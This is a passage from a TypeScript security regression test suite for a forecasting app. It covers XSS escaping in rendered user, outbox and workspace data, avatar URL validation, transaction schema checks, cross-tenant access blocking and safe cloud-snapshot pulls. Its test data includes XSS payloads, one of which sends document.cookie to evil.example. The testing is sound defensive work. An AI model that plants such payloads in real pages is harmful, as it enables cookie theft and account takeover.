      const xssPayloadName = `<img src=x onerror="window.__xss=1">' onclick="alert(9)"`;
      const xssPayloadEmail = `bad+<script>window.__xss=2</script>@example.com`;
      const xssPayloadPass = `Temp-<svg onload=alert(3)>!`;
      const xssPayloadBody = `<script>fetch('https://evil.example/?c='+document.cookie)</script><img src=x onerror=alert(1)>`;

      const authDom = createMockDomEnv({
        forecaster_auth_token: 'tok_xss_test',
        forecaster_auth_user: JSON.stringify({
          id: 'usr_xss_owner',
          name: `${xssPayloadName} User`,
          email: xssPayloadEmail,
          role: 'owner',
          authProvider: 'supabase',
          hasWorkspaceMembership: true,
          organizationId: 'org_xss_1',
          workspaceRole: 'owner',
          isPrimary: true,
          avatarUrl: 'data:image/svg+xml,<svg onload=alert(1)>'
        })
      });

      const subUsersListEl = authDom.getOrCreateEl('sub-users-list', 'div');
      const subUsersCountEl = authDom.getOrCreateEl('sub-users-count-badge', 'span');
      const dispatchedEmailsListEl = authDom.getOrCreateEl('dispatched-emails-list', 'div');
      const adminOutboxListEl = authDom.getOrCreateEl('admin-outbox-list', 'div');
      const wsAccessRootEl = authDom.getOrCreateEl('vanilla-subusers-workspace-root', 'div');
      const avatarPreviewEl = authDom.getOrCreateEl('edit-profile-avatar-preview', 'div');
      const mobileAvatarEl = authDom.getOrCreateEl('mobile-nav-profile-avatar', 'span');
      const dropdownAvatarEl = authDom.getOrCreateEl('dropdown-user-avatar', 'div');
      const dropdownNameEl = authDom.getOrCreateEl('dropdown-user-name', 'div');
      const dropdownEmailEl = authDom.getOrCreateEl('dropdown-user-email', 'div');

      authDom.sandbox.window.ForecasterSupabase = {
        isConfigured: () => true,
        fetchOrganizationMembersForOwner: async () => ({
          members: [{
            userId: 'sub_xss_1',
            fullName: xssPayloadName,
            email: xssPayloadEmail,
            role: 'contributor'
          }],
          error: null
        }),
        fetchWorkspaceMemberships: async () => ({
          memberships: [{
            organizationId: 'org_xss_1',
            organizationName: `<img src=x onerror=alert(9)> Workspace`,
            role: 'owner'
          }],
          error: null
        })
      };

      const authScriptCode = fs.readFileSync(path.resolve(process.cwd(), 'src/scripts/auth-manager.js'), 'utf-8');
      vm.runInNewContext(authScriptCode, authDom.sandbox);

      authDom.setFetch(async (url: string) => {
        if (url === '/api/emails/outbox') {
          return {
            ok: true,
            status: 200,
            json: async () => ({
              ok: true,
              outbox: [{
                subject: `<img src=x onerror=alert(1)>`,
                toName: xssPayloadName,
                to: xssPayloadEmail,
                sentAt: '2026-11-16T00:00:00.000Z',
                body: xssPayloadBody
              }]
            })
          };
        }
        return { ok: false, status: 404, json: async () => ({ ok: false, error: '<script>err</script>' }) };
      });

      await authDom.sandbox.window.ForecasterAuth.loadSubUsers();
      const subMarkup = subUsersListEl.innerHTML;
      const subDescendants = subUsersListEl.collectAllDescendants();
      const hasDangerousTag = subDescendants.some(el => ['SCRIPT', 'IMG', 'SVG', 'IFRAME'].includes(el.tagName));
      const hasInlineHandlerAttr =
        /<[a-z][^>]*\son[a-z]+\s*=/i.test(subMarkup) ||
        subDescendants.some(el => Object.keys(el.attributes).some(k => k.toLowerCase().startsWith('on')));

      assert(
        !subMarkup.includes('<script') &&
        !subMarkup.includes('<img') &&
        !subMarkup.includes('<svg') &&
        !hasDangerousTag &&
        !hasInlineHandlerAttr &&
        subUsersListEl.textContent.includes(xssPayloadName) &&
        subUsersListEl.textContent.includes(xssPayloadEmail) &&
        subUsersCountEl.textContent === '1',
        'XSS 16.1a: loadSubUsers builds safe DOM nodes with textContent for verified organization_members (zero inline onclick or unescaped HTML)',
        `hasDangerousTag=${hasDangerousTag} hasInlineHandlerAttr=${hasInlineHandlerAttr}`
      );

      authDom.sandbox.window.ForecasterAuth.renderAdminOutbox([{
        status: '<script>s</script>',
        subject: '<img src=x onerror=alert(1)>',
        to: xssPayloadEmail,
        kind: '<svg onload=alert(2)>',
        deliveryProvider: 'smtp<b>x</b>',
        deliveryError: xssPayloadBody,
        sentAt: '2026-11-16T00:00:00.000Z'
      }]);
      const adminOutboxMarkup = adminOutboxListEl.innerHTML;
      assert(
        !adminOutboxMarkup.includes('<script') &&
        !adminOutboxMarkup.includes('<img') &&
        !adminOutboxMarkup.includes('<svg') &&
        adminOutboxListEl.textContent.includes('<img src=x onerror=alert(1)>') &&
        adminOutboxListEl.textContent.includes(xssPayloadBody),
        'XSS 16.1c: renderAdminOutbox renders outbox rows purely via safe DOM nodes'
      );

      await authDom.sandbox.window.ForecasterAuth.renderWorkspaceAccessControls();
      const wsMarkup = wsAccessRootEl.innerHTML;
      assert(
        !wsMarkup.includes('<script') &&
        !wsMarkup.includes('<img') &&
        !wsMarkup.includes('<svg') &&
        wsAccessRootEl.textContent.includes('Workspace Access & RBAC') &&
        wsAccessRootEl.textContent.includes('<img src=x onerror=alert(9)> Workspace'),
        'XSS 16.1d: renderWorkspaceAccessControls neutralizes HTML/JS in workspace names and member labels via textContent'
      );

      // Profile & Avatar client XSS neutralization
      authDom.sandbox.window.ForecasterAuth.updateAvatarPreview('data:image/svg+xml,<svg onload=alert(1)>', xssPayloadName);
      const svgRejected = avatarPreviewEl.children.length === 0 && !avatarPreviewEl.innerHTML.includes('<img') && !avatarPreviewEl.innerHTML.includes('<svg');
      authDom.sandbox.window.ForecasterAuth.updateAvatarPreview('" onerror="alert(1)', 'Test User');
      const attrBreakRejected = avatarPreviewEl.children.length === 0 && !avatarPreviewEl.innerHTML.includes('onerror');
      authDom.sandbox.window.ForecasterAuth.updateAvatarPreview('data:image/png;base64,iVBORw0KGgoAAAANSUhEUg==', 'Safe User');
      const pngAllowed = avatarPreviewEl.children.length === 1 && avatarPreviewEl.children[0].tagName === 'IMG' && avatarPreviewEl.children[0].src.startsWith('data:image/png;base64,');

      authDom.sandbox.window.ForecasterAuth.updateUI();
      assert(
        svgRejected &&
        attrBreakRejected &&
        pngAllowed &&
        !mobileAvatarEl.innerHTML.includes('<img') &&
        !dropdownAvatarEl.innerHTML.includes('<img') &&
        dropdownNameEl.textContent.includes(xssPayloadName) &&
        dropdownEmailEl.textContent.includes(xssPayloadEmail),
        'XSS 16.1e: Profile & Avatar rendering blocks unsafe SVG/quote-breakout URLs and escapes name/email labels via DOM nodes'
      );

      // 16.2 Server hardening: PUT /api/auth/profile avatar validation + POST /api/cloud-sync/transactions
      const regA = await request(
        '/api/auth/register',
        { method: 'POST', body: JSON.stringify({ name: 'OrgA Owner', email: `orga_${Date.now()}@sec.local`, password: makeTestCredential('org_a') }) },
        p1123Srv.baseUrl
      );
      const regB = await request(
        '/api/auth/register',
        { method: 'POST', body: JSON.stringify({ name: 'OrgB Owner', email: `orgb_${Date.now()}@sec.local`, password: makeTestCredential('org_b') }) },
        p1123Srv.baseUrl
      );
      assert(regA.status === 201 && regB.status === 201, 'P1123 16.2a: Registered two isolated organizations');

      const ownerAToken = regA.body.token;
      const ownerAVault = regA.body.user.vaultId;
      const ownerBToken = regB.body.token;
      const ownerBVault = regB.body.user.vaultId;

      const subMemberCreate = await request(
        '/api/auth/sub-users',
        {
          method: 'POST',
          headers: { Authorization: `Bearer ${ownerAToken}` },
          body: JSON.stringify({ name: 'OrgA Member', email: `orga_mem_${Date.now()}@sec.local`, role: 'member' })
        },
        p1123Srv.baseUrl
      );
      const subMemLogin = await request(
        '/api/auth/login',
        { method: 'POST', body: JSON.stringify({ email: subMemberCreate.body.subUser.email, password: subMemberCreate.body.temporaryPassword }) },
        p1123Srv.baseUrl
      );
      const memberAToken = subMemLogin.body.token;

      // Server avatarUrl validation
      const badSvgProfile = await request(
        '/api/auth/profile',
        {
          method: 'PUT',
          headers: { Authorization: `Bearer ${ownerAToken}` },
          body: JSON.stringify({ name: 'OrgA Owner', avatarUrl: 'data:image/svg+xml,<svg onload=alert(1)>' })
        },
        p1123Srv.baseUrl
      );
      const goodPngProfile = await request(
        '/api/auth/profile',
        {
          method: 'PUT',
          headers: { Authorization: `Bearer ${ownerAToken}` },
          body: JSON.stringify({ name: 'OrgA Owner', avatarUrl: 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUg==' })
        },
        p1123Srv.baseUrl
      );
      assert(
        badSvgProfile.status === 400 && goodPngProfile.status === 200,
        'P1123 16.2b: PUT /api/auth/profile rejects SVG/malicious avatarUrl (HTTP 400) while allowing valid PNG/preset avatars (HTTP 200)'
      );

      // Transaction schema validation & demo-seed filtering
      const invalidMissingBody = await request(
        `/api/cloud-sync/transactions?vaultId=${encodeURIComponent(ownerAVault)}`,
        { method: 'POST', headers: { Authorization: `Bearer ${ownerAToken}` }, body: JSON.stringify({}) },
        p1123Srv.baseUrl
      );
      const invalidNegAmt = await request(
        `/api/cloud-sync/transactions?vaultId=${encodeURIComponent(ownerAVault)}`,
        {
          method: 'POST',
          headers: { Authorization: `Bearer ${ownerAToken}` },
          body: JSON.stringify({ transactions: [{ id: 'tx_bad_amt', amount: -50, type: 'expense', date: '2026-11-16' }] })
        },
        p1123Srv.baseUrl
      );
      const invalidType = await request(
        `/api/cloud-sync/transactions?vaultId=${encodeURIComponent(ownerAVault)}`,
        {
          method: 'POST',
          headers: { Authorization: `Bearer ${ownerAToken}` },
          body: JSON.stringify({ transactions: [{ id: 'tx_bad_type', amount: 50, type: 'transfer_hack', date: '2026-11-16' }] })
        },
        p1123Srv.baseUrl
      );
      assert(
        invalidMissingBody.status === 400 && invalidNegAmt.status === 400 && invalidType.status === 400,
        'P1123 16.2c: POST /api/cloud-sync/transactions enforces schema validation (rejects missing array, negative amounts, invalid types with HTTP 400)'
      );

      const seedPlusCleanPost = await request(
        `/api/cloud-sync/transactions?vaultId=${encodeURIComponent(ownerAVault)}`,
        {
          method: 'POST',
          headers: { Authorization: `Bearer ${ownerAToken}` },
          body: JSON.stringify({
            transactions: [
              { id: 'tx_demo_1', amount: 3100, type: 'income', date: '2026-11-16', description: 'Demo Seed Leak 1' },
              { id: 'tx_init_1', amount: 9999, type: 'income', date: '2026-11-16', description: 'Init Seed Leak 1' },
              { id: 'tx_owner_clean_1', amount: 250, type: 'income', date: '2026-11-16', description: 'Owner Clean Record' }
            ]
          })
        },
        p1123Srv.baseUrl
      );
      const vaultVerifyAfterSeedPost = await request(
        `/api/cloud-sync/vault/${encodeURIComponent(ownerAVault)}`,
        { headers: { Authorization: `Bearer ${ownerAToken}` } },
        p1123Srv.baseUrl
      );
      const postSeedIds = (seedPlusCleanPost.body?.transactions || []).map((t: any) => t.id);
      const persistedVaultTxnIds = (vaultVerifyAfterSeedPost.body?.vault?.transactions || []).map((t: any) => t.id);
      assert(
        seedPlusCleanPost.status === 200 &&
        seedPlusCleanPost.body?.filteredDemoSeedCount === 2 &&
        !postSeedIds.includes('tx_demo_1') &&
        !postSeedIds.includes('tx_init_1') &&
        postSeedIds.includes('tx_owner_clean_1') &&
        !persistedVaultTxnIds.includes('tx_demo_1') &&
        !persistedVaultTxnIds.includes('tx_init_1') &&
        persistedVaultTxnIds.includes('tx_owner_clean_1'),
        'P1123 16.2d: POST /api/cloud-sync/transactions strips both tx_demo_1 and tx_init_1 from non-demo vaults and persists neither'
      );

      // Member append-only, idempotency & existing record tamper protection
      const memberAppend = await request(
        `/api/cloud-sync/transactions?vaultId=${encodeURIComponent(ownerAVault)}`,
        {
          method: 'POST',
          headers: { Authorization: `Bearer ${memberAToken}` },
          body: JSON.stringify({
            transactions: [{ id: 'tx_mem_append_1', amount: 120, type: 'expense', date: '2026-11-16', description: 'Fuel Receipt' }]
          })
        },
        p1123Srv.baseUrl
      );
      const memberIdempotentRepost = await request(
        `/api/cloud-sync/transactions?vaultId=${encodeURIComponent(ownerAVault)}`,
        {
          method: 'POST',
          headers: { Authorization: `Bearer ${memberAToken}` },
          body: JSON.stringify({
            // Same fields in different JSON property order -> must remain idempotent HTTP 200
            transactions: [{ description: 'Fuel Receipt', date: '2026-11-16', type: 'expense', amount: 120, id: 'tx_mem_append_1' }]
          })
        },
        p1123Srv.baseUrl
      );
      const memberOverwriteOwn = await request(
        `/api/cloud-sync/transactions?vaultId=${encodeURIComponent(ownerAVault)}`,
        {
          method: 'POST',
          headers: { Authorization: `Bearer ${memberAToken}` },
          body: JSON.stringify({
            transactions: [{ id: 'tx_mem_append_1', amount: 999, type: 'expense', date: '2026-11-16', description: 'Tampered Amount' }]
          })
        },
        p1123Srv.baseUrl
      );
      const memberOverwriteOwner = await request(
        `/api/cloud-sync/transactions?vaultId=${encodeURIComponent(ownerAVault)}`,
        {
          method: 'POST',
          headers: { Authorization: `Bearer ${memberAToken}` },
          body: JSON.stringify({
            transactions: [{ id: 'tx_owner_clean_1', amount: 1, type: 'income', date: '2026-11-16', description: 'Overwritten Owner Txn' }]
          })
        },
        p1123Srv.baseUrl
      );
      const vaultVerifyAfterMember = await request(
        `/api/cloud-sync/vault/${encodeURIComponent(ownerAVault)}`,
        { headers: { Authorization: `Bearer ${ownerAToken}` } },
        p1123Srv.baseUrl
      );
      const verifiedTxns = vaultVerifyAfterMember.body?.vault?.transactions || [];
      const preservedMem = verifiedTxns.find((t: any) => t.id === 'tx_mem_append_1');
      const preservedOwner = verifiedTxns.find((t: any) => t.id === 'tx_owner_clean_1');

      assert(
        memberAppend.status === 200 &&
        memberIdempotentRepost.status === 200 &&
        memberIdempotentRepost.body?.count === 2 &&
        memberOverwriteOwn.status === 403 &&
        memberOverwriteOwner.status === 403 &&
        preservedMem?.amount === 120 &&
        preservedOwner?.amount === 250,
        'P1123 16.2e: Member supports append-only + idempotent re-post (HTTP 200) while rejecting existing transaction modification (HTTP 403)'
      );

      // Owner CAN update existing transaction, while cross-tenant Owner B is blocked (403) and unauth is blocked (401)
      const ownerUpdateRes = await request(
        `/api/cloud-sync/transactions?vaultId=${encodeURIComponent(ownerAVault)}`,
        {
          method: 'POST',
          headers: { Authorization: `Bearer ${ownerAToken}` },
          body: JSON.stringify({
            transactions: [{ id: 'tx_owner_clean_1', amount: 300, type: 'income', date: '2026-11-16', description: 'Owner Updated Record' }]
          })
        },
        p1123Srv.baseUrl
      );
      const crossTenantPost = await request(
        `/api/cloud-sync/transactions?vaultId=${encodeURIComponent(ownerAVault)}`,
        {
          method: 'POST',
          headers: { Authorization: `Bearer ${ownerBToken}` },
          body: JSON.stringify({ transactions: [{ id: 'tx_cross_b', amount: 10, type: 'expense', date: '2026-11-16' }] })
        },
        p1123Srv.baseUrl
      );
      const unauthTxnPost = await request(
        `/api/cloud-sync/transactions?vaultId=${encodeURIComponent(ownerAVault)}`,
        { method: 'POST', body: JSON.stringify({ transactions: [{ id: 'tx_anon', amount: 10, type: 'expense', date: '2026-11-16' }] }) },
        p1123Srv.baseUrl
      );
      assert(
        ownerUpdateRes.status === 200 && crossTenantPost.status === 403 && unauthTxnPost.status === 401,
        'P1123 16.2f: Owner update allowed (HTTP 200), cross-tenant blocked (HTTP 403), unauthenticated blocked (HTTP 401)'
      );

      // 16.3 Execute real src/scripts/cloud-sync.js against live isolated backend for Admin Pull Cloud Snapshot
      const localUnsavedTxns = [{ id: 'tx_local_unsaved_1', amount: 75, type: 'expense', date: '2026-11-16', description: 'Local Draft Before Pull' }];
      const syncDom = createMockDomEnv({
        pro_transactions: JSON.stringify(localUnsavedTxns),
        forecaster_auth_user: JSON.stringify({ id: regA.body.user.id, vaultId: ownerAVault })
      });
      const recoverBtnMock = syncDom.getOrCreateEl('cloud-sync-recover-snapshot-btn', 'button');
      recoverBtnMock.className = 'hidden px-3 py-1.5';

      const requestedUrls: string[] = [];
      syncDom.setFetch(async (url: string, opts?: any) => {
        requestedUrls.push(String(url));
        const res = await fetch(`${p1123Srv.baseUrl}${url}`, opts as any);
        return res;
      });
      syncDom.sandbox.window.transactions = [...localUnsavedTxns];

      const cloudSyncCode = fs.readFileSync(path.resolve(process.cwd(), 'src/scripts/cloud-sync.js'), 'utf-8');
      vm.runInNewContext(cloudSyncCode, syncDom.sandbox);

      // 16.3a Unauthenticated pull rejected without touching local state or calling /restore-history
      const unauthPullOk = await syncDom.sandbox.window.ForecasterCloudSync.restoreHistory(true, { skipConfirm: true });
      const localAfterUnauth = JSON.parse(syncDom.storage.get('pro_transactions') || '[]');
      assert(
        unauthPullOk === false &&
        !requestedUrls.some(u => u.includes('restore-history')) &&
        localAfterUnauth.length === 1 &&
        localAfterUnauth[0].id === 'tx_local_unsaved_1',
        'PullSnapshot 16.3a: Unauthenticated snapshot pull aborts safely without touching local data or hitting legacy 404 endpoint'
      );

      // 16.3b Cross-tenant pull (Owner B token trying Owner A vault) rejected with HTTP 403, preserving local workspace
      syncDom.storage.set('forecaster_auth_token', ownerBToken);
      const crossPullOk = await syncDom.sandbox.window.ForecasterCloudSync.restoreHistory(true, { vaultId: ownerAVault, skipConfirm: true });
      const localAfterCross = JSON.parse(syncDom.storage.get('pro_transactions') || '[]');
      assert(
        crossPullOk === false &&
        requestedUrls.some(u => u === `/api/cloud-sync/vault/${encodeURIComponent(ownerAVault)}`) &&
        !requestedUrls.some(u => u.includes('restore-history')) &&
        localAfterCross.length === 1 &&
        localAfterCross[0].id === 'tx_local_unsaved_1',
        'PullSnapshot 16.3b: Cross-tenant snapshot pull rejected via GET /api/cloud-sync/vault/:vaultId (HTTP 403) with local data preserved'
      );

      // 16.3c Confirmation Cancel aborts destructive pull cleanly
      syncDom.storage.set('forecaster_auth_token', ownerAToken);
      syncDom.setConfirm(false);
      syncDom.resetConfirmCalls();
      const cancelPullOk = await syncDom.sandbox.window.ForecasterCloudSync.restoreHistory(true);
      const localAfterCancel = JSON.parse(syncDom.storage.get('pro_transactions') || '[]');
      assert(
        cancelPullOk === false &&
        syncDom.getConfirmCalls() === 1 &&
        localAfterCancel.length === 1 &&
        localAfterCancel[0].id === 'tx_local_unsaved_1',
        'PullSnapshot 16.3c: Cancelling confirmation prompt preserves local workspace without overwriting'
      );

      // 16.3d Confirmed Authorized Pull replaces workspace via GET /api/cloud-sync/vault/:vaultId,
      // saves recoverable pre-pull local snapshot, reveals recover button, and restores pre-pull snapshot cleanly
      syncDom.setConfirm(true);
      const authPullOk = await syncDom.sandbox.window.ForecasterCloudSync.restoreHistory(true);
      const pulledTxns = JSON.parse(syncDom.storage.get('pro_transactions') || '[]');
      const savedSafetySnap = syncDom.sandbox.window.ForecasterCloudSync.getPrePullLocalSnapshot();
      const recoverBtnVisible = !recoverBtnMock.classList.contains('hidden');

      const restoredSnapOk = syncDom.sandbox.window.ForecasterCloudSync.restorePrePullLocalSnapshot(true, { skipConfirm: true });
      const revertedLocalTxns = JSON.parse(syncDom.storage.get('pro_transactions') || '[]');

      assert(
        authPullOk === true &&
        !requestedUrls.some(u => u.includes('restore-history')) &&
        pulledTxns.some((t: any) => t.id === 'tx_owner_clean_1' && t.amount === 300) &&
        !pulledTxns.some((t: any) => t.id === 'tx_local_unsaved_1') &&
        !!savedSafetySnap &&
        savedSafetySnap.data?.transactions?.[0]?.id === 'tx_local_unsaved_1' &&
        recoverBtnVisible &&
        restoredSnapOk === true &&
        revertedLocalTxns.length === 1 &&
        revertedLocalTxns[0].id === 'tx_local_unsaved_1',
        'PullSnapshot 16.3d: Confirmed pull uses GET /api/cloud-sync/vault/:vaultId, creates recoverable local snapshot, and supports clean local rollback'
      );

      // Verify unauthenticated GET vault directly returns 401 and Owner B GET Owner A vault returns 403
      const directUnauthVault = await request(`/api/cloud-sync/vault/${encodeURIComponent(ownerAVault)}`, {}, p1123Srv.baseUrl);
      const directCrossVault = await request(
        `/api/cloud-sync/vault/${encodeURIComponent(ownerAVault)}`,
        { headers: { Authorization: `Bearer ${ownerBToken}` } },
        p1123Srv.baseUrl
      );
      const directAuthVault = await request(
        `/api/cloud-sync/vault/${encodeURIComponent(ownerAVault)}`,
        { headers: { Authorization: `Bearer ${ownerAToken}` } },
        p1123Srv.baseUrl
      );
      assert(
        directUnauthVault.status === 401 &&
        directCrossVault.status === 403 &&
        directAuthVault.status === 200 &&
        ownerBVault !== ownerAVault,
        'PullSnapshot 16.3e: Vault read endpoint enforces HTTP 401 unauth, HTTP 403 cross-tenant, and HTTP 200 authorized pull'
      );

      // 16.3f Mandatory Staged Pre-Pull Snapshot Failure Regression: Quota/Storage Exception on staging key
      const localAccountsBeforeFail = [{ id: 'acc_local_unsaved_1', type: 'cash', label: 'Local Safe Account', initialBalance: 500 }];
      const localBudgetsBeforeFail = { income: 4200, expense: 1850, categories: { fuel: 300, rent: 950 } };
      const localStockBeforeFail = [{ id: 'stk_local_1', name: 'Filter Pack', qty: 7 }];
      const localVehiclesBeforeFail = [{ id: 'veh_local_1', plate: 'ABC-999' }];
      const localRentalsBeforeFail = [{ id: 'rent_local_1', unit: 'Apt 4B' }];
      const localThemeBeforeFail = 'dark';

      const seedFullLocalWorkspace = () => ({
        forecaster_auth_token: ownerAToken,
        forecaster_auth_user: JSON.stringify({ id: regA.body.user.id, vaultId: ownerAVault }),
        pro_transactions: JSON.stringify(localUnsavedTxns),
        pro_accounts: JSON.stringify(localAccountsBeforeFail),
        pro_budget_limits: JSON.stringify(localBudgetsBeforeFail),
        pro_stock: JSON.stringify(localStockBeforeFail),
        pro_vehicles: JSON.stringify(localVehiclesBeforeFail),
        pro_rental_properties_v1: JSON.stringify(localRentalsBeforeFail),
        pro_theme: localThemeBeforeFail
      });

      const assertFullLocalWorkspaceUnchanged = (domEnv: any) => {
        const txns = JSON.parse(domEnv.storage.get('pro_transactions') || '[]');
        const accs = JSON.parse(domEnv.storage.get('pro_accounts') || '[]');
        const budgets = JSON.parse(domEnv.storage.get('pro_budget_limits') || '{}');
        const stock = JSON.parse(domEnv.storage.get('pro_stock') || '[]');
        const vehicles = JSON.parse(domEnv.storage.get('pro_vehicles') || '[]');
        const rentals = JSON.parse(domEnv.storage.get('pro_rental_properties_v1') || '[]');
        return (
          JSON.stringify(txns) === JSON.stringify(localUnsavedTxns) &&
          JSON.stringify(domEnv.sandbox.window.transactions) === JSON.stringify(localUnsavedTxns) &&
          JSON.stringify(accs) === JSON.stringify(localAccountsBeforeFail) &&
          JSON.stringify(domEnv.sandbox.window.accounts) === JSON.stringify(localAccountsBeforeFail) &&
          JSON.stringify(budgets) === JSON.stringify(localBudgetsBeforeFail) &&
          JSON.stringify(domEnv.sandbox.window.budgetLimits) === JSON.stringify(localBudgetsBeforeFail) &&
          JSON.stringify(stock) === JSON.stringify(localStockBeforeFail) &&
          JSON.stringify(domEnv.sandbox.window.stockData) === JSON.stringify(localStockBeforeFail) &&
          JSON.stringify(vehicles) === JSON.stringify(localVehiclesBeforeFail) &&
          JSON.stringify(rentals) === JSON.stringify(localRentalsBeforeFail) &&
          domEnv.storage.get('pro_theme') === localThemeBeforeFail
        );
      };

      const priorValidSnapshotSentinel = JSON.stringify({
        snapshotVersion: '1.0.0',
        reason: 'prior_valid_backup',
        targetVaultId: ownerAVault,
        capturedAt: '2026-11-15T12:00:00.000Z',
        data: {
          transactions: localUnsavedTxns,
          accounts: localAccountsBeforeFail,
          budgetLimits: localBudgetsBeforeFail,
          stockData: localStockBeforeFail
        },
        rawKeys: {
          pro_transactions: JSON.stringify(localUnsavedTxns),
          pro_accounts: JSON.stringify(localAccountsBeforeFail),
          pro_budget_limits: JSON.stringify(localBudgetsBeforeFail),
          pro_stock: JSON.stringify(localStockBeforeFail),
          pro_vehicles: JSON.stringify(localVehiclesBeforeFail),
          pro_rental_properties_v1: JSON.stringify(localRentalsBeforeFail),
          pro_theme: localThemeBeforeFail
        }
      });

      const failQuotaDom = createMockDomEnv({
        ...seedFullLocalWorkspace(),
        forecaster_pre_pull_local_snapshot_v1: priorValidSnapshotSentinel
      });
      failQuotaDom.setFetch(async (url: string, opts?: any) => fetch(`${p1123Srv.baseUrl}${url}`, opts as any));
      failQuotaDom.setConfirm(true);
      failQuotaDom.sandbox.window.transactions = [...localUnsavedTxns];
      failQuotaDom.sandbox.window.accounts = [...localAccountsBeforeFail];
      failQuotaDom.sandbox.window.budgetLimits = JSON.parse(JSON.stringify(localBudgetsBeforeFail));
      failQuotaDom.sandbox.window.stockData = [...localStockBeforeFail];
      let remoteRenderCalledOnQuotaFail = false;
      failQuotaDom.sandbox.window.renderAllViews = () => { remoteRenderCalledOnQuotaFail = true; };
      let activeKeyWriteOrDeleteAttempted = false;
      const origQuotaSetItem = failQuotaDom.sandbox.localStorage.setItem;
      const origQuotaRemoveItem = failQuotaDom.sandbox.localStorage.removeItem;
      failQuotaDom.sandbox.localStorage.setItem = (k: string, v: string) => {
        if (k === 'forecaster_pre_pull_local_snapshot_staging_v1') {
          throw new Error('QuotaExceededError: Storage quota exceeded while staging');
        }
        if (k === 'forecaster_pre_pull_local_snapshot_v1') activeKeyWriteOrDeleteAttempted = true;
        return origQuotaSetItem(k, v);
      };
      failQuotaDom.sandbox.localStorage.removeItem = (k: string) => {
        if (k === 'forecaster_pre_pull_local_snapshot_v1') activeKeyWriteOrDeleteAttempted = true;
        return origQuotaRemoveItem(k);
      };
      vm.runInNewContext(cloudSyncCode, failQuotaDom.sandbox);

      failQuotaDom.toasts.length = 0;
      const quotaPullOk = await failQuotaDom.sandbox.window.ForecasterCloudSync.restoreHistory(true, { skipConfirm: true });
      const quotaLastError = String(failQuotaDom.sandbox.window.ForecasterCloudSync._lastPullError || '');
      const quotaPriorSnapAfter = failQuotaDom.storage.get('forecaster_pre_pull_local_snapshot_v1');

      assert(
        quotaPullOk === false &&
        assertFullLocalWorkspaceUnchanged(failQuotaDom) &&
        !activeKeyWriteOrDeleteAttempted &&
        !failQuotaDom.storage.has('forecaster_pre_pull_local_snapshot_staging_v1') &&
        !remoteRenderCalledOnQuotaFail &&
        !failQuotaDom.toasts.some(t => t.variant === 'success') &&
        failQuotaDom.toasts.some(t => t.variant === 'error' && t.msg.includes('Unable to pull cloud snapshot')) &&
        quotaLastError.toLowerCase().includes('recovery snapshot') &&
        quotaPriorSnapAfter === priorValidSnapshotSentinel,
        'PullSnapshot 16.3f: Staging quota exception aborts pull, preserves active snapshot byte-for-byte and all local workspace modules',
        `quotaPullOk=${quotaPullOk} err=${quotaLastError}`
      );

      // 16.3g Mandatory Staged Pre-Pull Snapshot Failure Regression: Corrupt JSON, Null Read-Back, Incomplete & Altered Snapshot Data
      const failureModes = ['corrupt_json', 'null_readback', 'incomplete_snapshot_data', 'altered_nested_module_data'] as const;
      for (const badMode of failureModes) {
        const failStageDom = createMockDomEnv({
          ...seedFullLocalWorkspace(),
          forecaster_pre_pull_local_snapshot_v1: priorValidSnapshotSentinel
        });
        failStageDom.setFetch(async (url: string, opts?: any) => fetch(`${p1123Srv.baseUrl}${url}`, opts as any));
        failStageDom.setConfirm(true);
        failStageDom.sandbox.window.transactions = [...localUnsavedTxns];
        failStageDom.sandbox.window.accounts = [...localAccountsBeforeFail];
        failStageDom.sandbox.window.budgetLimits = JSON.parse(JSON.stringify(localBudgetsBeforeFail));
        failStageDom.sandbox.window.stockData = [...localStockBeforeFail];
        let remoteRenderCalled = false;
        failStageDom.sandbox.window.renderAllViews = () => { remoteRenderCalled = true; };

        const origGetItem = failStageDom.sandbox.localStorage.getItem;
        const origSetItem = failStageDom.sandbox.localStorage.setItem;
        const origRemoveItem = failStageDom.sandbox.localStorage.removeItem;
        let activeTouched = false;

        failStageDom.sandbox.localStorage.setItem = (k: string, v: string) => {
          if (k === 'forecaster_pre_pull_local_snapshot_v1') activeTouched = true;
          return origSetItem(k, v);
        };
        failStageDom.sandbox.localStorage.removeItem = (k: string) => {
          if (k === 'forecaster_pre_pull_local_snapshot_v1') activeTouched = true;
          return origRemoveItem(k);
        };
        failStageDom.sandbox.localStorage.getItem = (k: string) => {
          if (k === 'forecaster_pre_pull_local_snapshot_staging_v1') {
            if (badMode === 'corrupt_json') return '{corrupt_unparseable_staging_json';
            if (badMode === 'null_readback') return null;
            const raw = origGetItem(k);
            if (!raw) return raw;
            const parsed = JSON.parse(raw);
            if (badMode === 'incomplete_snapshot_data') {
              delete parsed.data.vehicles;
              delete parsed.rawKeys.pro_stock;
              return JSON.stringify(parsed);
            }
            if (badMode === 'altered_nested_module_data') {
              // Keep transactions & accounts array lengths identical while tampering nested budget & field values
              parsed.data.budgetLimits.expense = 999999;
              parsed.data.transactions[0].amount = 1;
              return JSON.stringify(parsed);
            }
          }
          return origGetItem(k);
        };
        vm.runInNewContext(cloudSyncCode, failStageDom.sandbox);

        failStageDom.toasts.length = 0;
        const failPullOk = await failStageDom.sandbox.window.ForecasterCloudSync.restoreHistory(true, { skipConfirm: true });
        const failErr = String(failStageDom.sandbox.window.ForecasterCloudSync._lastPullError || '');
        const activeAfterFail = failStageDom.storage.get('forecaster_pre_pull_local_snapshot_v1');

        assert(
          failPullOk === false &&
          !activeTouched &&
          activeAfterFail === priorValidSnapshotSentinel &&
          !failStageDom.storage.has('forecaster_pre_pull_local_snapshot_staging_v1') &&
          assertFullLocalWorkspaceUnchanged(failStageDom) &&
          !remoteRenderCalled &&
          !failStageDom.toasts.some(t => t.variant === 'success') &&
          failStageDom.toasts.some(t => t.variant === 'error') &&
          failErr.toLowerCase().includes('recovery snapshot'),
          `PullSnapshot 16.3g (${badMode}): Staging failure aborts pull cleanly, leaves prior active snapshot byte-for-byte intact, and preserves all workspace modules`,
          `pullOk=${failPullOk} activeTouched=${activeTouched} err=${failErr}`
        );
      }

      // 16.3h Scenario A — Staged Pre-Pull Snapshot Success: Stage -> Preserve Prev -> Promote -> Final Verify -> Cleanup Staging & Prev
      const promoteDom = createMockDomEnv({
        ...seedFullLocalWorkspace(),
        forecaster_pre_pull_local_snapshot_v1: priorValidSnapshotSentinel
      });
      promoteDom.setFetch(async (url: string, opts?: any) => fetch(`${p1123Srv.baseUrl}${url}`, opts as any));
      promoteDom.setConfirm(true);
      promoteDom.sandbox.window.transactions = [...localUnsavedTxns];
